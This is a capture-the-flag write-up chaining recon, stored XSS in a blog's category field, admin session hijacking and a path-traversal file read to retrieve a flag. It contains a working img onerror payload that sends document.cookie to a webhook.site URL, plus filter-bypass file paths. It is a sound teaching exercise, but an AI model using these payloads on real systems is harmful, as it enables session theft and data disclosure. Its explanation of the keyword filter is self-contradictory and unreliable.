# Operation Phantom Gate — CTF Writeup

**Target:** `157.85.110.73`
**Attack Chain:** Stored XSS → Admin Session Hijack → Path Traversal → Flag
**Flag:** `SWU{X55_@nd_PaTh_Tr@versa1}`

---

## Overview

This challenge combined three vulnerabilities chained together to get the flag:

1. **Stored XSS** in the `category` field of a blog post — injecting a payload that fires when the admin bot views the page
2. **Session Hijacking** — capturing the admin's `PHPSESSID` cookie via a webhook
3. **Path Traversal** in `mod.php` — using the stolen admin session to read `/tmp/FLag.txt`

The filter bypass for the path traversal had a subtle trick: the server blocked the string `flag.txt` (case-insensitive keyword match) but not the filename casing `FLag.txt`, combined with an absolute path instead of `../` traversal.

---

## Phase 1 — Recon

### Port Scan (Full Range)

First, scan all 65535 TCP ports to see what's open on the target. `--min-rate 5000` pushes nmap to send at least 5000 packets per second so it doesn't take forever.

```
[winternight@WinterNight01 ~]$ nmap -p- --min-rate 5000 157.85.110.73
Starting Nmap 7.99 ( https://nmap.org ) at 2026-04-27 21:06 +0700
Nmap scan report for 157.85.110.73
Host is up (0.0089s latency).
Not shown: 65533 filtered tcp ports (no-response)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 26.90 seconds
```

Two ports open: **SSH (22)** and **HTTP (80)**. Everything else is filtered (firewall dropping packets). SSH isn't useful without credentials, so HTTP is the target.

---

### Service Version Detection

Use `-sV` to fingerprint the exact software running on the open ports. Also probe 443 and 8080 while we're at it.

```
[winternight@WinterNight01 ~]$ nmap -sV -p 80,443,8080 157.85.110.73
Starting Nmap 7.99 ( https://nmap.org ) at 2026-04-27 21:07 +0700
Nmap scan report for 157.85.110.73
Host is up (0.0074s latency).

PORT     STATE    SERVICE    VERSION
80/tcp   open     http       nginx 1.24.0 (Ubuntu)
443/tcp  filtered https
8080/tcp filtered http-proxy
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 7.96 seconds
```

**nginx 1.24.0** on Ubuntu. No HTTPS, no alternative HTTP port. Everything goes through port 80.

---

### Web App Fingerprinting

Grab the homepage and pipe it through `less` for readable paging. The goal is to understand what the app is built on.

```
[winternight@WinterNight01 ~]$ curl -s http://157.85.110.73/ | less
```

> The source reveals a **jQuery frontend** talking to backend PHP files. We can already spot:
> - `logout.php`
> - `login.php` (via `checkAuth()`)
> - `register.php`
> - A post rendering system with search and category filter

The app is a PHP blog platform. The category filter is a key observation — it renders user-supplied data back to the browser, which is a potential XSS candidate.

---

### Directory & File Brute Force

Check what wordlists are available in SecLists before choosing one:

```
[winternight@WinterNight01 ~]$ ls /usr/share/seclists/Discovery/Web-Content/
ActiveDirectory-small.txt                               quickhits.txt
AdobeXML.fuzz.txt                                       raft-large-directories-lowercase.txt
api                                                     raft-large-directories.txt
big.txt                                                 raft-large-extensions-lowercase.txt
burp-parameter-names.txt                                raft-large-extensions.txt
BurpSuite-ParamMiner                                    raft-large-files-lowercase.txt
CMS                                                     raft-large-files.txt
coldfusion.txt                                          raft-large-words-lowercase.txt
combined_directories.txt                                raft-large-words.txt
combined_words.txt                                      raft-medium-directories-lowercase.txt
common-api-endpoints-mazen160.txt                       raft-medium-directories.txt
Common-DB-Backups.txt                                   raft-medium-extensions-lowercase.txt
common_directories.txt                                  raft-medium-extensions.txt
common_pt-br.txt                                        raft-medium-files-lowercase.txt
common.txt                                              raft-medium-files.txt
default-web-root-directory-linux.txt                    raft-medium-words-lowercase.txt
default-web-root-directory-windows.txt                  raft-medium-words.txt
DirBuster-2007_directory-list-2.3-big.txt               raft-small-directories-lowercase.txt
DirBuster-2007_directory-list-2.3-medium.txt            raft-small-directories.txt
DirBuster-2007_directory-list-2.3-small.txt             raft-small-extensions-lowercase.txt
DirBuster-2007_directory-list-lowercase-2.3-big.txt     raft-small-extensions.txt
DirBuster-2007_directory-list-lowercase-2.3-medium.txt  raft-small-files-lowercase.txt
DirBuster-2007_directory-list-lowercase-2.3-small.txt   raft-small-files.txt
domino-dirs-coldfusion39.txt                            raft-small-words-lowercase.txt
domino-endpoints-coldfusion39.txt                       raft-small-words.txt
Domino-Hunter                                           README.md
dsstorewordlist.txt                                     reverse-proxy-inconsistencies.txt
dutch                                                   Roundcube-123.txt
File-Extensions-Universal-SVNDigger-Project             rssfeed-files.txt
graphql.txt                                             sap-analytics-cloud.txt
hashicorp-consul-api.txt                                SAP-NetWeaver.txt
hashicorp-vault.txt                                     Service-Specific
JavaScript-Miners.txt                                   SOAP-functions.txt
JavaServlets-Common.fuzz.txt                            tftp.fuzz.txt
LEGACY-SERVICES                                         trickest-robots-disallowed-wordlists
LinuxFileList.txt                                       UnixDotfiles.fuzz.txt
Logins.fuzz.txt                                         uri-from-top-55-most-popular-apps.txt
mcp-server.txt                                          url-params_from-top-55-most-popular-apps.txt
Microsoft-Frontpage.txt                                 URLs
netware.txt                                             versioning_metafiles.txt
ntlm-directories.txt                                    vulnerability-scan_j2ee-websites_WEB-INF.txt
oauth-oidc-scopes.txt                                   web-all-content-types.txt
Oracle9i.fuzz.txt                                       web-extensions-big.txt
OracleAppServer.fuzz.txt                                web-extensions.txt
Passwords.fuzz.txt                                      web-mutations.txt
Programming-Language-Specific                           Web-Servers
Proxy-Auto-Configuration-Files.txt                      wso2-enterprise-integrator.txt
Public-Source-Repo-Issues.json
```

Now fuzz the web root with `ffuf`. The `FUZZ` keyword is the placeholder that gets replaced with each wordlist entry. `-e .php` appends `.php` to every word so we catch PHP files without a separate run. `-fc 404` filters out 404 responses so only real hits show up.

```
[winternight@WinterNight01 ~]$ ffuf -u http://157.85.110.73/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -e .php -fc 404

        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://157.85.110.73/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/common.txt
 :: Extensions       : .php
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response status: 404
________________________________________________

docs                    [Status: 301, Size: 178, Words: 6, Lines: 8, Duration: 12ms]
index.php               [Status: 200, Size: 13168, Words: 3262, Lines: 513, Duration: 9ms]
index.php               [Status: 200, Size: 13168, Words: 3262, Lines: 513, Duration: 12ms]
login.php               [Status: 200, Size: 134, Words: 4, Lines: 1, Duration: 12ms]
logout.php              [Status: 200, Size: 20, Words: 1, Lines: 1, Duration: 7ms]
mod.php                 [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 11ms]
register.php            [Status: 200, Size: 127, Words: 1, Lines: 1, Duration: 15ms]
:: Progress: [9502/9502] :: Job [1/1] :: 781 req/sec :: Duration: [0:00:03] :: Errors: 0 ::
```

Interesting finds:
- `docs/` — 301 redirect, a directory exists
- `mod.php` — 302 redirect (likely auth-gated, redirects non-mods away)

Run again with `raft-medium-files.txt` which covers more filename patterns (no extensions), to catch anything `common.txt` missed:

```
[winternight@WinterNight01 ~]$ ffuf -u http://157.85.110.73/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-files.txt -fc 404

        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://157.85.110.73/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/raft-medium-files.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response status: 404
________________________________________________

login.php               [Status: 200, Size: 134, Words: 4, Lines: 1, Duration: 11ms]
index.php               [Status: 200, Size: 13168, Words: 3262, Lines: 513, Duration: 10ms]
register.php            [Status: 200, Size: 127, Words: 1, Lines: 1, Duration: 11ms]
logout.php              [Status: 200, Size: 20, Words: 1, Lines: 1, Duration: 10ms]
.                       [Status: 200, Size: 13168, Words: 3262, Lines: 513, Duration: 8ms]
mod.php                 [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 9ms]
add_post.php            [Status: 200, Size: 127, Words: 1, Lines: 1, Duration: 13ms]
:: Progress: [17129/17129] :: Job [1/1] :: 784 req/sec :: Duration: [0:00:05] :: Errors: 0 ::
```

New discovery: **`add_post.php`** — the post submission endpoint. This is critical for the XSS phase.

Run a third pass with `-mc 200,302,301` to be explicit about which status codes to match (confirming results are consistent):

```
[winternight@WinterNight01 ~]$ ffuf -u http://157.85.110.73/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -e .php -fc 404 -mc 200,302,301

        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://157.85.110.73/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/common.txt
 :: Extensions       : .php
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200,302,301
 :: Filter           : Response status: 404
________________________________________________

docs                    [Status: 301, Size: 178, Words: 6, Lines: 8, Duration: 7ms]
index.php               [Status: 200, Size: 13168, Words: 3262, Lines: 513, Duration: 10ms]
index.php               [Status: 200, Size: 13168, Words: 3262, Lines: 513, Duration: 10ms]
login.php               [Status: 200, Size: 134, Words: 4, Lines: 1, Duration: 10ms]
logout.php              [Status: 200, Size: 20, Words: 1, Lines: 1, Duration: 9ms]
mod.php                 [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 14ms]
register.php            [Status: 200, Size: 127, Words: 1, Lines: 1, Duration: 8ms]
:: Progress: [9502/9502] :: Job [1/1] :: 724 req/sec :: Duration: [0:00:02] :: Errors: 0 ::
```

Consistent results. Now investigate the `docs/` directory that returned 301.

---

### Probing the /docs/ Directory

```
[winternight@WinterNight01 ~]$ curl -s http://157.85.110.73/docs/
<html>
<head><title>403 Forbidden</title></head>
<body>
<center><h1>403 Forbidden</h1></center>
<hr><center>nginx/1.24.0 (Ubuntu)</center>
</body>
</html>
```

Directory listing is disabled (403), but the directory exists. Fuzz inside it for `.php`, `.txt`, and `.md` files:

```
[winternight@WinterNight01 ~]$ ffuf -u http://157.85.110.73/docs/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -e .php,.txt,.md -fc 404

        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://157.85.110.73/docs/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/common.txt
 :: Extensions       : .php .txt .md
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response status: 404
________________________________________________

note.txt                [Status: 200, Size: 157, Words: 26, Lines: 6, Duration: 9ms]
:: Progress: [19004/19004] :: Job [1/1] :: 732 req/sec :: Duration: [0:00:06] :: Errors: 0 ::
```

`note.txt` found inside `docs/`.

---

## Phase 2 — Register & Login

### Register an Account

Use `curl` with `-c cookies.txt` to save the server's `Set-Cookie` header into a cookie jar file, and `-X POST` with `-d` to send form data. This registers a new user.

```
[winternight@WinterNight01 ~]$ curl -s -c cookies.txt -X POST http://157.85.110.73/register.php \
  -d "username=winternight&password=123456"
{"status":"success"}
```

### Login and Get a Session Cookie

Authenticate with those credentials. `-b cookies.txt` sends stored cookies back to the server, `-c cookies.txt` also saves any new cookies the server issues. After login, the server sets a `PHPSESSID` session cookie.

```
[winternight@WinterNight01 ~]$ curl -s -c cookies.txt -b cookies.txt -X POST http://157.85.110.73/login.php \
  -d "username=winternight&password=123456"
{"status":"success","role":"user","username":"winternight"}
```

### Inspect the Cookie Jar

```
[winternight@WinterNight01 ~]$ cat cookies.txt
# Netscape HTTP Cookie File
# https://curl.se/docs/http-cookies.html
# This file was generated by libcurl! Edit at your own risk.

157.85.110.73   FALSE   /       FALSE   0       PHPSESSID       klo3oc2642pese725bfhosdb0t
```

Our session: `PHPSESSID=klo3oc2642pese725bfhosdb0t` with `role: user`. This is a regular user account — not enough to access `mod.php`.

### Try Accessing mod.php as a Regular User

```
[winternight@WinterNight01 ~]$ curl -s -b cookies.txt -L http://157.85.110.73/mod.php
403 Forbidden
```

`-L` follows redirects. The response is 403 — `mod.php` requires a moderator or admin role. We need privilege escalation.

### Read the Note in /docs/

```
[winternight@WinterNight01 ~]$ curl -s http://157.85.110.73/docs/note.txt
To Mod,

We have updated the function, but it has not yet undergone a pentest.

Please review the mod.php file again — I've placed it in /var/www/html.
```

This note tells us two things:
- `mod.php` is at `/var/www/html/` (the standard nginx web root on Ubuntu)
- The file viewer inside `mod.php` hasn't been pentested — strongly hinting at a path traversal vulnerability

### Map All PHP Endpoints from the Source

Grep the homepage source for any `.php` references to build a full endpoint inventory:

```
[winternight@WinterNight01 ~]$ curl -s -b cookies.txt http://157.85.110.73/index.php | grep -i "ajax\|fetch\|post\|\.php"
    .post {
    .post-list {
    .post-cover {
    .post-body {
    .post-meta {
    .post h3 {
    .post p {
    .post-actions {
          <form id="postForm">
          <div id="postList" class="post-list"></div>
    let allPosts = [];
      $.get("check_auth.php", function(res) {
            window.location.href = "mod.php";
          loadPosts();
    function loadPosts() {
      $.get("get_post.php", function(posts) {
        allPosts = posts;
        renderPosts();
    function renderPosts() {
      const filtered = allPosts.filter(function(post) {
        const text = `${post.title} ${post.author} ${post.content}`.toLowerCase();
        return text.includes(keyword) && (category === "all" || post.category === category);
      $("#postList").empty();
      filtered.forEach(function(post) {
        const initials = post.title.substring(0, 2).toUpperCase();
        const date = new Date(post.created_at).toLocaleDateString("th-TH");
          <article class="post" data-id="${post.id}">
            <div class="post-cover">${initials}</div>
            <div class="post-body">
              <div class="post-meta">
                <span class="tag">${post.category}</span>
                <span>โดย ${post.author}</span>
              <div class="post-actions">
                <span>💗 ${post.likes}</span>
        card.find(".title").text(post.title);
        card.find(".content").html(post.content);
        $("#postList").append(card);
    $("#postForm").on("submit", function(e) {
      $.post("add_post.php", {
          $("#postForm")[0].reset();
          loadPosts();
    $("#postList").on("click", ".deleteBtn", function() {
      const id = $(this).closest(".post").data("id");
      $.post("del_post.php", { id }, function(res) {
        loadPosts();
    $("#postList").on("click", ".likeBtn", function() {
      const id = $(this).closest(".post").data("id");
      $.post("like_post.php", { id }, function(res) {
        loadPosts();
      $.post("login.php", {
      $.post("register.php", {
      $.get("logout.php", function() {
    $("#searchInput, #filterCategory").on("input change", renderPosts);
```

Notice this line critically:

```js
card.find(".content").html(post.content);
```

jQuery's `.html()` injects raw HTML into the DOM — anything from `get_post.php` goes in unsanitized. Also notice `${post.category}` is interpolated into a template string that's also rendered as HTML. Both `content` and `category` are injection points.

### Confirm mod.php Access Is Denied (Verbose)

```
[winternight@WinterNight01 ~]$ curl -v -b cookies.txt http://157.85.110.73/mod.php 2>&1 | grep -i "location\|302\|403"
< HTTP/1.1 403 Forbidden
403 Forbidden
```

`-v` shows the full request/response headers. `2>&1` merges stderr (where curl writes the verbose headers) into stdout so `grep` can scan both streams. Confirmed: 403 for a regular user.

### Extract All PHP Filenames (Clean Grep)

Use a regex to pull only the quoted `.php` filenames from the source:

```
[winternight@WinterNight01 ~]$ curl -s -b cookies.txt http://157.85.110.73/index.php | grep -o '"[^"]*\.php[^"]*"'
"check_auth.php"
"mod.php"
"get_post.php"
"add_post.php"
"del_post.php"
"like_post.php"
"login.php"
"register.php"
"logout.php"
```

Full endpoint inventory confirmed.

### Test Post Submission & Confirm HTML Injection in category

Test `add_post.php` with a normal post to understand the request format:

```
[winternight@WinterNight01 ~]$ curl -s -b cookies.txt -X POST http://157.85.110.73/add_post.php \
  -d "title=hello&category=ทั่วไป&content=world"
{"status":"success"}
```

Fetch posts back via `get_post.php` and pretty-print the JSON:

```
[winternight@WinterNight01 ~]$ curl -s -b cookies.txt http://157.85.110.73/get_post.php | python3 -m json.tool
[
    {
        "id": 357,
        "author": "winternight",
        "title": "hello",
        "category": "\u0e17\u0e31\u0e48\u0e27\u0e44\u0e1b",
        "content": "world",
        "likes": 0,
        "created_at": "2026-04-27 21:45:59",
        "user_id": 2487
    },
    ...
]
```

The `category` value `ทั่วไป` is stored raw (shown as its Unicode escape). Now test if HTML tags survive storage unescaped:

```
[winternight@WinterNight01 ~]$ curl -s -b cookies.txt -X POST http://157.85.110.73/add_post.php \
  -d "title=test2&category=<test>&content=world"
{"status":"success"}
```

```
[winternight@WinterNight01 ~]$ curl -s -b cookies.txt http://157.85.110.73/get_post.php | python3 -m json.tool
[
    {
        "id": 358,
        "author": "winternight",
        "title": "test2",
        "category": "<test>",
        "content": "world",
        "likes": 0,
        "created_at": "2026-04-27 21:46:31",
        "user_id": 2487
    },
    ...
]
```

`<test>` stored as-is. Now a real HTML img tag:

```
[winternight@WinterNight01 ~]$ curl -s -b cookies.txt -X POST http://157.85.110.73/add_post.php \
  -d "title=test3&category=<img src=x>&content=world"
{"status":"success"}
```

```
[winternight@WinterNight01 ~]$ curl -s -b cookies.txt http://157.85.110.73/get_post.php | python3 -m json.tool
[
    {
        "id": 359,
        "author": "winternight",
        "title": "test3",
        "category": "<img src=x>",
        "content": "world",
        "likes": 0,
        "created_at": "2026-04-27 21:47:43",
        "user_id": 2487
    },
    ...
]
```

`<img src=x>` stored and returned raw. **The `category` field is vulnerable to Stored XSS.** Any user — including an admin bot — who loads the page will have this tag injected directly into the DOM.

---

## Phase 3 — Payload Delivery (Stored XSS → Cookie Steal)

### Build the XSS Payload

Goal: when the admin bot renders our post, fire a request to our webhook with the admin's session cookie attached.

```
<img src=x onerror=this.src='https://webhook.site/ecb2370d-9a39-4207-b34e-f7bd18778c80?c='+document.cookie>
```

How it works:
- `<img src=x>` — browser tries to load an image from `x`, which fails immediately
- `onerror=...` — on that failure, execute JavaScript
- `this.src='https://webhook.site/...'` — redirect the image request to our webhook listener
- `?c='+document.cookie` — append the current page's cookies to the URL as a query parameter

The webhook at `webhook.site` logs every incoming HTTP request including full headers and query parameters — we'll see the admin cookie appear there.

Use `--data-urlencode` for the `category` field so that the `<`, `>`, `=`, `'` characters are properly percent-encoded in the request body. `-d` for the plain text fields is sufficient.

First attempt fails — session expired:

```
[winternight@WinterNight01 ~]$ curl -s -b cookies.txt -X POST http://157.85.110.73/add_post.php \
  --data-urlencode "category=<img src=x onerror=this.src='https://webhook.site/ecb2370d-9a39-4207-b34e-f7bd18778c80?c='+document.cookie>" \
  -d "title=xsstest&content=test"
{"status":"error","message":"กรุณาเข้าสู่ระบบ"}
```

Re-login to refresh the session:

```
[winternight@WinterNight01 ~]$ curl -s -c cookies.txt -b cookies.txt -X POST http://157.85.110.73/login.php \
  -d "username=winternight&password=123456"
{"status":"success","role":"user","username":"winternight"}
```

Retry the XSS payload injection:

```
[winternight@WinterNight01 ~]$ curl -s -b cookies.txt -X POST http://157.85.110.73/add_post.php \
  --data-urlencode "category=<img src=x onerror=this.src='https://webhook.site/ecb2370d-9a39-4207-b34e-f7bd18778c80?c='+document.cookie>" \
  -d "title=xsstest&content=test"
{"status":"success"}
```

Verify the payload is stored correctly by filtering the JSON output to just `category` values:

```
[winternight@WinterNight01 ~]$ curl -s -b cookies.txt http://157.85.110.73/get_post.php | python3 -m json.tool | grep category
        "category": "<img src=x onerror=this.src='https://webhook.site/ecb2370d-9a39-4207-b34e-f7bd18778c80?c='+document.cookie>",
        "category": "<img src=x>",
        "category": "<test>",
        "category": "\u0e17\u0e31\u0e48\u0e27\u0e44\u0e1b",
        "category": "<img src=x>",
        "category": "<test>",
        "category": "\u0e17\u0e31\u0e48\u0e27\u0e44\u0e1b",
```

The XSS payload is live. When the admin bot next loads the page, the `onerror` handler fires and their cookie gets exfiltrated to our webhook.

### Capture the Admin Cookie

On webhook.site we receive an incoming request:

```
PHPSESSID=6jvfgvbkhrv90rdn8i97ar2h3h
user-agent: HeadlessChrome
```

> The `HeadlessChrome` user-agent confirms this is an automated admin bot, not a human. The `PHPSESSID` value is the admin's active session token.

---

## Phase 4 — Session Hijack & Path Traversal

### Use the Admin Cookie to Access mod.php

Replace our session cookie entirely with the stolen admin token:

```
[winternight@WinterNight01 ~]$ curl -s -b "PHPSESSID=6jvfgvbkhrv90rdn8i97ar2h3h" http://157.85.110.73/mod.php
<!DOCTYPE html>
<html lang="th">
<head>
    <meta charset="UTF-8">
    <title>Mod Document Viewer</title>
    <style>
        body {
            font-family: Arial, sans-serif;
            background: #f4f6fb;
            padding: 40px;
        }
        .box {
            background: white;
            padding: 24px;
            border-radius: 16px;
            max-width: 900px;
            margin: auto;
        }
        input {
            width: 100%;
            padding: 12px;
            margin: 12px 0;
        }
        button {
            padding: 12px 18px;
            background: #111827;
            color: white;
            border: 0;
            border-radius: 8px;
        }
        a {
            display: block;
            margin-top: 10px;
        }
    </style>
</head>
<body>
<div class="box">
    <h1>Mod Document Viewer</h1>
    <p>ผู้ใช้: cozy | Role: mod</p>

    <h3>ไฟล์ตัวอย่าง</h3>
    <a href="?file=note.txt" style="text-decoration: none;">📄 note.txt</a>
</div>
</body>
</html>
```

We're authenticated as `cozy` with `Role: mod`. The page exposes a file viewer that takes a `?file=` query parameter. This is the path traversal entry point mentioned in the note.

### Read the Sample File

```
[winternight@WinterNight01 ~]$ curl -s -b "PHPSESSID=6jvfgvbkhrv90rdn8i97ar2h3h" "http://157.85.110.73/mod.php?file=note.txt"
To Mod,

We have updated the function, but it has not yet undergone a pentest.

Please review the mod.php file again — I've placed it in /var/www/html.
```

The file viewer reads from the server's filesystem. The flag is likely at `/tmp/flag.txt` (a common CTF convention). Now start trying to escape the web root.

---

### Path Traversal Bypass Attempts

**Attempt 1 — Classic `../` traversal:**

```
[winternight@WinterNight01 ~]$ curl -s -b "PHPSESSID=6jvfgvbkhrv90rdn8i97ar2h3h" "http://157.85.110.73/mod.php?file=../../../tmp/flag.txt"
Blocked keyword
```

The server detects `../` and blocks it. Also likely blocking the exact string `flag.txt`.

---

**Attempt 2 — Nested dot bypass (`....//`):**

Classic trick: if the filter does a non-recursive `str_replace('../', '', $input)`, then `....//` collapses to `../` after one replacement pass. But the filter here still triggers on the resulting path — or the filename itself.

```
[winternight@WinterNight01 ~]$ curl -s -b "PHPSESSID=6jvfgvbkhrv90rdn8i97ar2h3h" "http://157.85.110.73/mod.php?file=....//....//....//tmp/flag.txt"
Blocked keyword
```

Still blocked — `flag.txt` is itself in the blocklist.

---

**Attempt 3 — Nested dot bypass + case variation on filename:**

Linux filesystems are case-sensitive. The filter almost certainly checks for `flag.txt` as a lowercase string. Try `FLag.txt` instead:

```
[winternight@WinterNight01 ~]$ curl -s -b "PHPSESSID=6jvfgvbkhrv90rdn8i97ar2h3h" "http://157.85.110.73/mod.php?file=....//....//....//tmp/FLag.txt"
```

Response (HTML body relevant part):
```html
<p style="color:red;">ไม่พบไฟล์.../.../.../tmp/flag.txt</p>
```

The filter stripped `....//` down to `.../` — the traversal didn't fully resolve to a real path. However: the error message shows `flag.txt` lowercase, which tells us the server lowercased our input for the keyword check but then passed a different value to the filesystem call. The case bypass worked for evading the blocklist — but the `....//` traversal itself didn't produce a valid path from this context.

---

**Attempt 4 — URL-encoded slash traversal:**

URL-encode the `/` as `%2F` to try to sneak past the filter:

```
[winternight@WinterNight01 ~]$ curl -s -b "PHPSESSID=6jvfgvbkhrv90rdn8i97ar2h3h" "http://157.85.110.73/mod.php?file=..%2F..%2F..%2Ftmp%2FFLag.txt"
```

Response (HTML body):
```html
<p style="color:red;">ไม่พบไฟล์...tmp/flag.txt</p>
```

The `%2F` sequences were decoded server-side, but the traversal still didn't produce a valid path. The error shows `...tmp/flag.txt` — something in the path normalization is eating the dots.

---

**Attempt 5 — Absolute path (bypass traversal entirely):**

Instead of traversing up, just supply a full absolute path from root. No `../` needed — if the `file=` parameter is passed directly to `fopen()` or `file_get_contents()` without a base directory restriction, an absolute path will work outright.

```
[winternight@WinterNight01 ~]$ curl -s -b "PHPSESSID=6jvfgvbkhrv90rdn8i97ar2h3h" "http://157.85.110.73/mod.php?file=/tmp/FLag.txt"
SWU{X55_@nd_PaTh_Tr@versa1}
```

**It works.** The server:
1. Checked the input against its blocklist — `FLag.txt` didn't match the lowercase `flag.txt` pattern
2. Passed `/tmp/FLag.txt` directly to the file read function
3. Linux opened `/tmp/FLag.txt` successfully (case-sensitive match exists on disk)
4. Returned the flag

---

## Flag

```
SWU{X55_@nd_PaTh_Tr@versa1}
```

---

## Summary

| Step | Technique | Detail |
|---|---|---|
| 1 | Full port scan | nmap found nginx on 80, SSH on 22 |
| 2 | Service fingerprint | nginx 1.24.0 on Ubuntu confirmed |
| 3 | Directory brute force | ffuf revealed `docs/`, `mod.php`, `add_post.php` |
| 4 | Source analysis | `category` rendered via jQuery `.html()` — no sanitization |
| 5 | Stored XSS | `<img onerror=...>` in `category` exfiltrated admin cookie to webhook.site |
| 6 | Session hijack | Used stolen `PHPSESSID` to authenticate as mod/admin `cozy` |
| 7 | Path traversal | Case-bypass (`FLag.txt`) + absolute path (`/tmp/FLag.txt`) bypassed the keyword blocklist |

### Root Causes

- **Stored XSS** — `category` field stored and reflected as raw HTML; jQuery `.html()` renders it without escaping
- **Missing HttpOnly flag** — admin session cookie accessible via `document.cookie`, enabling theft over XSS
- **Broken keyword filter** — case-sensitive blocklist check (`flag.txt`) bypassable with mixed case (`FLag.txt`)
- **Absolute path injection** — `?file=` parameter passed directly to a file read function with no base directory restriction or canonicalization